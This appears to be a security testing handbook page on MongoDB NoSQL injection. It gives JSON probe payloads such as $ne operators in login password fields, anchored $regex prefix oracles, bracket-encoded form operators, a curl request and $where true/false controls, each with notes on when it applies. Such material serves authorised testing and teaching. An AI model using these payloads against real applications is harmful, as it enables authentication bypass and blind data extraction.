---
title: NoSQL Injection
description: >-
  MongoDB-oriented query-shape probes for operator injection, boolean differences, regex matching, and JSON parser boundaries.
icon: leaf
layout:
  width: default
  title:
    visible: true
  description:
    visible: true
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: true
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
  anchors:
    visible: true
---

# NoSQL Injection

## NoSQL Injection — MongoDB Query Shapes

{% hint style="info" %}
**What is NoSQL Injection?**

NoSQL injection occurs when input changes a datastore query's structure or expression. MongoDB operator injection often depends on an application accepting an object where it expected a scalar string. JSON decoding, form parsers, ODM casting, and explicit field validation determine whether a payload reaches the database as an operator.
{% endhint %}

<details open>

<summary>Scalar vs. Operator Objects</summary>

These login-shaped examples assume the application places username and password directly into a MongoDB filter. They do not apply to applications that enforce string types or verify password hashes separately.

{% code title="Known scalar control" overflow="wrap" %}
```json
{"username":"demo","password":"invalid-marker"}
```
{% endcode %}

{% code title="Not-equal operator in a password field" overflow="wrap" %}
```json
{"username":"demo","password":{"$ne":"invalid-marker"}}
```
{% endcode %}

{% code title="Compare an empty operator result" overflow="wrap" %}
```json
{"username":"demo","password":{"$in":[]}}
```
{% endcode %}

An empty $in list matches no values; compare with a known matching control.

{% code title="Prefix operator in a username field" overflow="wrap" %}
```json
{"username":{"$regex":"^demo$"},"password":"invalid-marker"}
```
{% endcode %}

{% code title="Explicit equality object" overflow="wrap" %}
```json
{"username":{"$eq":"demo"},"password":"invalid-marker"}
```
{% endcode %}

A changed validation response can reveal how objects are cast or rejected.

</details>

<details open>

<summary>Query-Document Endpoints</summary>

These are entire filter documents, not fragments for a scalar field. Use only where the application accepts a search filter or spreads input into a query.

{% code title="Find a known marker document" overflow="wrap" %}
```json
{"label":"NOSQL_MARKER"}
```
{% endcode %}

{% code title="True and false numeric controls" overflow="wrap" %}
```json
{"count":{"$gt":-1}}
{"count":{"$lt":0}}
```
{% endcode %}

Submit separately against a dataset with known non-negative counts.

{% code title="Compare missing and present fields" overflow="wrap" %}
```json
{"label":{"$exists":true}}
{"label":{"$exists":false}}
```
{% endcode %}

Field existence reveals query behaviour only when the responses expose match differences.

{% code title="Union two known search branches" overflow="wrap" %}
```json
{"$or":[{"label":"NOSQL_MARKER"},{"label":"SECOND_MARKER"}]}
```
{% endcode %}

{% code title="Constrain through an explicit conjunction" overflow="wrap" %}
```json
{"$and":[{"label":"NOSQL_MARKER"},{"active":true}]}
```
{% endcode %}

</details>

<details open>

<summary>Regex & Blind Differences</summary>

Use anchored short patterns so response differences have a clear meaning. A regex operator proves query control, not JavaScript execution.

{% code title="Exact marker match" overflow="wrap" %}
```json
{"label":{"$regex":"^NOSQL_MARKER$"}}
```
{% endcode %}

{% code title="One-character prefix decision" overflow="wrap" %}
```json
{"label":{"$regex":"^N"}}
{"label":{"$regex":"^Z"}}
```
{% endcode %}

Submit separately; a boolean response may expose a prefix oracle.

{% code title="Case-insensitive marker match" overflow="wrap" %}
```json
{"label":{"$regex":"^nosql_marker$","$options":"i"}}
```
{% endcode %}

</details>

<details open>

<summary>Transport & Server-Side JavaScript</summary>

Form bracket syntax is parser-specific. Server-side JavaScript is a different feature and should not be inferred from accepted query operators.

{% code title="Bracket-form operator notation" overflow="wrap" %}
```text
username=demo&password%5B%24ne%5D=invalid-marker
```
{% endcode %}

Produces an object only when the server's form parser supports nested bracket keys.

{% code title="Send JSON without shell expansion of dollar keys" overflow="wrap" %}
```bash
curl 'https://app.example/search' -H 'Content-Type: application/json' --data '{"label":{"$eq":"NOSQL_MARKER"}}'
```
{% endcode %}

{% code title="Legacy JavaScript true/false controls" overflow="wrap" %}
```json
{"$where":"return true"}
{"$where":"return false"}
```
{% endcode %}

Submit separately only if the full filter reaches MongoDB. $where is deprecated starting in MongoDB 8.0 and can be disabled; it is not supported by every MongoDB-compatible service.

</details>

